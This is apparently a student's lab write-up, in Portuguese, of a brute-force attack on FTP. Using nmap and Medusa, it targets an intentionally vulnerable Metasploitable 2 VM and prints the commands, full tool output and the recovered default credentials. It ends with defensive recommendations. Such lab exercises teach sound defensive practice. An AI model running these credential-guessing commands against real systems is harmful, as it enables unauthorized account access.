# 🛡️ Simulação de Ataque de Força Bruta com Medusa e Medidas de Prevenção

Projeto prático desenvolvido durante o **Bootcamp Santander - Cibersegurança do Zero à Prática** da [DIO](https://dio.me), com foco em auditoria de segurança, simulação controlada de força bruta e estratégias de mitigação defensiva.

---

## 📌 Visão Geral do Cenário

Este projeto teve como objetivo configurar um laboratório isolado de segurança da informação para demonstrar a suscetibilidade de serviços de rede antigos e credenciais fracas a ataques de força bruta (*Brute Force* e *Password Spraying*), além de propor soluções concretas de endurecimento (*hardening*).

### 🖥️ Topologia do Laboratório
* **Máquina Atacante:** Kali Linux (rede *Host-Only*)
* **Máquina Alvo:** Metasploitable 2 (rede *Host-Only*)
* **Hipervisor:** Oracle VM VirtualBox

*(Print da tela do VirtualBox em execução)*
![Ambiente Configurado](Imagens/Virtual-box-configurado.png)

---

## 🛠️ Ferramentas Utilizadas

* **VirtualBox:** Criação do ambiente isolado e seguro de testes.
* **Nmap:** Varredura e enumeração de portas e versões de serviços ativos.
* **Medusa:** Ferramenta modular e paralela de auditoria e teste de credenciais.
* **FTP Client:** Validação manual do acesso após obtenção das credenciais.

---

## 🚀 Passo a Passo da Execução

### 1. Reconhecimento de Rede (Nmap)
Inicialmente, realizou-se uma varredura para identificar os serviços expostos na máquina alvo:

```bash
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV 192.168.1.112
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-26 09:04 -0500
Nmap scan report for 192.168.1.112
Host is up (0.00022s latency).
Not shown: 977 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login?
514/tcp  open  tcpwrapped
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs         2-4 (RPC #100003)
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11         (access denied)
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
MAC Address: 08:00:27:1C:94:49 (Oracle VirtualBox virtual NIC)
Service Info: Hosts:  metasploitable.localdomain, irc.Metasploitable.LAN; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.44 seconds
```
> Identificado o serviço FTP ativo na porta 21 (vsftpd 2.3.4).
```bash
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
```

*(Print da tela do terminal mostrando o resultado)*
![Scan Nmap](Imagens/Scan-nmap.png)

### 2. Preparação das Wordlists
Criou-se uma lista direcionada para o teste de conceito:
* `usuarios.txt`: Lista com nomes comuns de administração.
* `senhas.txt`: Lista com combinações comuns e a senha real do ambiente de testes.

```bash
┌──(kali㉿kali)-[~]
└─$ echo -e "user\nmsfadmin\nadmin\ntoot" > users.txt
                                                                                                 
┌──(kali㉿kali)-[~]
└─$ echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

```
*(Print da tela do terminal mostrando o resultado)*
![Criando Wordlists](Imagens/Criando-wordlists.png)

### 3. Ataque de Força Bruta com Medusa (Serviço FTP)
Executou-se o Medusa contra o alvo:

```bash
┌──(kali㉿kali)-[~]
└─$ medusa -h 192.168.1.112 -U users.txt -P pass.txt -M ftp -t 6
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: password (1 of 4 complete)
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: 123456 (2 of 4 complete)
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: qwerty (3 of 4 complete)
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: msfadmin (4 of 4 complete)
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: msfadmin (1 of 4 complete)
2026-11-26 09:12:05 ACCOUNT FOUND: [ftp] Host: 192.168.1.112 User: msfadmin Password: msfadmin [SUCCESS]
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: 123456 (2 of 4 complete)
2026-11-26 09:12:05 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: password (3 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: msfadmin (2 of 4, 4 complete) Password: qwerty (4 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: password (1 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: 123456 (2 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (3 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: toot (4 of 4, 5 complete) Password: 123456 (1 of 4 complete)
2026-11-26 09:12:08 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
2026-11-26 09:12:11 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: toot (4 of 4, 5 complete) Password: password (2 of 4 complete)
2026-11-26 09:12:11 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: toot (4 of 4, 5 complete) Password: qwerty (3 of 4 complete)
2026-11-26 09:12:11 ACCOUNT CHECK: [ftp] Host: 192.168.1.112 (1 of 1, 0 complete) User: toot (4 of 4, 5 complete) Password: msfadmin (4 of 4 complete)

```

**Resultado:**
O Medusa identificou com sucesso as credenciais válidas:
```bash 
2026-11-26 09:12:05 ACCOUNT FOUND: [ftp] Host: 192.168.1.112 User: msfadmin Password: msfadmin [SUCCESS]
```

*(Print da tela do terminal mostrando o resultado)*
![Sucesso do Medusa](Imagens/Medusa-ftp.png)

### 4. Validação do Acesso
Para validar o resultado, conectou-se manualmente via cliente FTP com as credenciais descobertas:

```bash
┌──(kali㉿kali)-[~]
└─$ ftp 192.168.1.112
Connected to 192.168.1.112.
220 (vsFTPd 2.3.4)
Name (192.168.1.112:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```
*(Print do login efetuado com sucesso)*
![Login FTP](Imagens/Login-ftp.png)

---

## 🔒 Análise de Risco & Recomendações de Mitigação (Defesa)

A facilidade com que o ataque foi bem-sucedido decorre do uso de protocolos sem criptografia e da ausência de controles contra múltiplas tentativas erradas. Para prevenir esse vetor em ambientes de produção, recomendam-se as seguintes práticas:

1. **Implementação de Rate Limiting e Bloqueio Temporário:**
   * Utilizar ferramentas como o **Fail2ban** para bloquear temporariamente endereços IP após um número consecutivo de falhas de autenticação.
2. **Políticas de Senhas Fortes:**
   * Exigir senhas com comprimento mínimo (12+ caracteres), combinação de maiúsculas, minúsculas, números e caracteres especiais, evitando termos de dicionário.
3. **Autenticação Multifator (MFA / 2FA):**
   * Mesmo que a senha seja comprometida por força bruta, o segundo fator impede o acesso não autorizado.
4. **Desativação de Protocolos Inseguros:**
   * Substituir o FTP convencional (porta 21, texto claro) por protocolos seguros com transporte criptografado, como **SFTP** (porta 22) ou **FTPS**.
5. **Monitoramento e Alertas:**
   * Configurar ferramentas de monitoramento de logs (SIEM) para alertar picos anômalos de requisições de autenticação com erro.

---

## 👨‍💻 Autor

Desenvolvido por **Leonardo Miguel**  
* [LinkedIn](https://www.linkedin.com/in/leonardo-miguel-francisco-bispo-b2480b165)
* [GitHub](https://github.com/LeoRomero11)